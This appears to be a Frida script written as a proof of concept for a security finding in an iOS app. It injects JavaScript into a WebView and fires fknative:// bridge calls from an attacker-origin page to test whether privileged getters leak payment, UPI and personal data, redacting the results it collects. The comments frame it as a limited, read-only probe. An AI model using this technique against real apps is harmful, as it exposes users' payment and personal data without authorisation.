import ObjC from "frida-objc-bridge";
// <FINDING-ID> impact-expansion probe: from an already-loaded attacker-origin page in the MAIN
// WebViewNativeBridge webview, invoke READ-ONLY privileged getters via fknative:// and capture
// what the bridge hands back. Confirms the bridge leaks payment/UPI/PII, not just session.
// READ-ONLY method set only. No setJWTTokens/performLogout/registerAppAndSaveNpciToken/downloadFile.
// All returned values redacted (len/prefix, recursive) before leaving the device.
const C = ObjC.classes;
function sched(fn){ ObjC.schedule(ObjC.mainQueue, fn); }

function redactObj(o){
  if (o===null) return null;
  if (typeof o==='string') return o.length>10? ('len='+o.length+' pfx='+o.slice(0,3)) : o;
  if (typeof o!=='object') return o;
  const out=Array.isArray(o)?[]:{};
  for (const k in o){ out[k]=redactObj(o[k]); }
  return out;
}
function redactMaybeJSON(s){
  if (s===null||s===undefined) return null;
  const t=''+s;
  try{ return redactObj(JSON.parse(t)); }catch(e){ return (t.length>10?('len='+t.length+' pfx='+t.slice(0,4)):t); }
}

function evalJS(wv, js){
  return new Promise((res)=>{
    sched(()=>{
      try{
        wv.evaluateJavaScript_completionHandler_(C.NSString.stringWithString_(js),
          new ObjC.Block({retType:'void', argTypes:['object','object'], implementation:(v,e)=>{
            let s=null; try{ s=(v&&!v.isNull())?new ObjC.Object(v).toString():null; }catch(x){ s='<'+x+'>'; }
            let er=null; try{ er=(e&&!e.isNull())?new ObjC.Object(e).toString():null; }catch(x){}
            res({v:s, e:er});
          }}));
      }catch(x){ res({v:null,e:''+x}); }
    });
  });
}

rpc.exports = {
  // methods: array of no-arg getter names. Injects collector + fires fknative for each.
  async invoke(ptr, methods){
    const wv = new ObjC.Object(new NativePointer(ptr));
    // define collector + per-method callbacks
    let setup = 'window.__res=window.__res||{};';
    methods.forEach(m=>{
      setup += 'window["cb_'+m+'"]=function(x){try{window.__res["'+m+'"]=(typeof x==="string"?x:JSON.stringify(x));}catch(e){window.__res["'+m+'"]="EXC:"+e;}};';
      setup += 'window["eb_'+m+'"]=function(x){try{window.__res["'+m+'"]="ERR:"+(typeof x==="string"?x:JSON.stringify(x));}catch(e){window.__res["'+m+'"]="ERREXC";}};';
    });
    await evalJS(wv, setup);
    // fire each with a small spacing using nested setTimeouts in-page
    let fire = 'var ms=['+methods.map(m=>'"'+m+'"').join(',')+'];var i=0;(function go(){if(i>=ms.length)return;var m=ms[i++];'+
      'var p={method:m,args:{},onSuccess:"cb_"+m,onError:"eb_"+m};'+
      'window.location.href="fknative://"+encodeURIComponent(JSON.stringify(p));'+
      'setTimeout(go,250);})();';
    await evalJS(wv, fire);
    return 'fired '+methods.length+' methods';
  },
  async collect(ptr){
    const wv = new ObjC.Object(new NativePointer(ptr));
    const r = await evalJS(wv, 'JSON.stringify(window.__res||{})');
    let obj={}; try{ obj=JSON.parse(r.v||'{}'); }catch(e){ return {parseErr:r.v}; }
    const red={};
    for (const k in obj){ red[k]=redactMaybeJSON(obj[k]); }
    return red;
  },
  // fire ONE method, poll in-page for up to ~3s, return raw result + diagnostics
  async probe1(ptr, method){
    const wv = new ObjC.Object(new NativePointer(ptr));
    const setup = 'window.__r1=null;window.__err1=null;'+
      'window.cbx=function(x){window.__r1=(typeof x==="string"?x:JSON.stringify(x));};'+
      'window.ebx=function(x){window.__err1="ERR:"+(typeof x==="string"?x:JSON.stringify(x));};'+
      'try{var p={method:"'+method+'",args:{},onSuccess:"cbx",onError:"ebx"};'+
      'window.location.href="fknative://"+encodeURIComponent(JSON.stringify(p));}catch(e){window.__err1="THROW:"+e;}';
    await evalJS(wv, setup);
    for (let i=0;i<12;i++){
      await new Promise(r=>setTimeout(r,250));
      const r = await evalJS(wv, 'JSON.stringify({r:window.__r1,e:window.__err1,hasCb:typeof window.cbx})');
      try{ const o=JSON.parse(r.v); if(o.r!==null||o.e!==null) return {method:method, raw: redactMaybeJSON(o.r), err:o.e, hasCb:o.hasCb, iter:i}; }catch(e){}
    }
    return {method:method, raw:null, err:null, note:'no callback within 3s'};
  },
  async pageinfo(ptr){
    const wv = new ObjC.Object(new NativePointer(ptr));
    const r = await evalJS(wv, '[location.href, location.origin].join("\\u0001")');
    return r.v;
  }
};
